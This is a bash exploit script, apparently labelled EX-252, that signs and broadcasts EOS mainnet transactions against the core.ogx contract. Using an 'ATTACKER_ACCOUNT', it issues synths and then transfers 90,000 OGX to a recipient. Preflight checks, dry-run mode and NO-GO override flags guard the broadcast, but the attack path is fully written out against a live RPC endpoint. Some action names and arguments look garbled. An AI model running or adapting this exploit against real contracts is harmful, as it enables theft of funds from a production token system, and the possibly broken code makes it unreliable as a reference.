#!/usr/bin/env bash
# EX-252 chain-native EOS signed-transaction script (cleos), guarded and NO-GO.
# Reads EOS_PRIVATE_KEY, ATTACKER_ACCOUNT from env only; never prints keys.
# On live state this aborts at preflight because core.ogx oracle rates are stale.
set -euo pipefail
cd "$(dirname "$0")"
MODE="${1:---dry-run}"
EOS_RPC_URL="${EOS_RPC_URL:-https://eos.greymass.com}"
ATTACKER="${ATTACKER_ACCOUNT:-}"
RECIPIENT="${RECIPIENT_ACCOUNT:-}"
OGX_AMOUNT="${OGX_AMOUNT:-90000.00000000 OGX}"
CORE_HASH=8056c9df22aad6e91cd65caa78281cd22983e9b022387d8e1e6ffbb9dabda0c7
STALE_PERIOD=604800

post() { curl -s --max-time 25 -X POST "$EOS_RPC_URL/v1/chain/$1" -H 'Content-Type: application/json' -d "$2"; }
preflight_fresh() {
  local chain head htime head_epoch got rates max_ts age
  chain=$(post get_info '{}' | jq -r .chain_id)
  [ "$chain" = "aca376f206b8fc25a6ed44dbdc66547c36c6c33e3a119ffbeaef943642f0e906" ] || { echo "ABORT: wrong chain $chain" >&2; exit 1; }
  post get_info '{}' >/dev/null
  head=$(post get_info '{}' | jq -r .head_block_num)
  htime=$(post get_info '{}' | jq -r .head_block_time)
  head_epoch=$(date -u -d "$htime" +%s)
  got=$(post get_code_hash '{"account_name":"core.ogx"}' | jq -r .code_hash)
  [ "$got" = "$CORE_HASH" ] || { echo "ABORT: core.ogx codehash changed $got" >&2; exit 1; }
  rates=$(post get_table_rows '{"json":true,"code":"core.ogx","scope":"core.ogx","table":"currrundrate","limit":100}')
  max_ts=$(echo "$rates" | jq -r '[.rows[].timestamp]|max')
  age=$((head_epoch - max_ts))
  echo "core.ogx codehash OK; head_block=$head head_time=$htime latest_rate_ts=$max_ts age=${age}s stale_period=${STALE_PERIOD}s"
  if [ "$age" -gt "$STALE_PERIOD" ]; then
    echo "ABORT (NO-GO): core.ogx rates are stale; issurmsynths/issuesynths/exchange revert 'A synth or OGX rate is stale'. Admin-only refresh required." >&2
    return 1
  fi
  return 0
}

if ! preflight_fresh; then
  echo "No transaction signed or broadcast."
  exit 1
fi

if [ "$MODE" != "--broadcast" ] && [ "$MODE" != "broadcast" ]; then
  echo "[dry-run] rates fresh; intended actions: issurmsynths(attacker) -> transferstle(attacker, recipient, OGX_AMOUNT). No key used."
  exit 0
fi
[ "${CONFIRM_BROADCAST:-NO}" = "YES" ] || { echo "ABORT: set CONFIRM_BROADCAST=YES" >&2; exit 1; }
[ "${CONFIRM_NO_GO_OVERRIDE:-NO}" = "YES" ] || { echo "ABORT: EX-252 is NO-GO; set CONFIRM_NO_GO_OVERRIDE=YES only for research reproduction" >&2; exit 1; }
: "${EOS_PRIVATE_KEY:?set EOS_PRIVATE_KEY in env only}"
: "${ATTACKER:?set ATTACKER_ACCOUNT env}"
: "${RECIPIENT:?set RECIPIENT_ACCOUNT env}"
TMPW=$(mktemp -d /tmp/ex252_wallet.XXXXXX)
trap 'rm -rf "$TMPW"' EXIT
WALLET=ex252wallet
PWFILE="$TMPW/pw.txt"
cleos wallet create -n "$WALLET" --file "$PWFILE" >/dev/null
cleos wallet unlock -n "$WALLET" --password "$(cat "$PWFILE")" >/dev/null 2>&1 || true
cleos wallet import -n "$WALLET" --private-key "$EOS_PRIVATE_KEY" >/dev/null
C="cleos -u $EOS_RPC_URL"
$C push action core.ogx issurmsynths "{\"amount\":\"$ATTACKER\"}" -p "$ATTACKER@active"
$C push action core.ogx transferstle "{\"from\":\"$ATTACKER\",\"to\":\"$RECIPIENT\",\"quantity\":\"$OGX_AMOUNT\",\"memo\":\"EX-252 reproduction\"}" -p "$ATTACKER@active"
echo "Submitted one hop (recipient still needs its own key to call issurmsynths)."
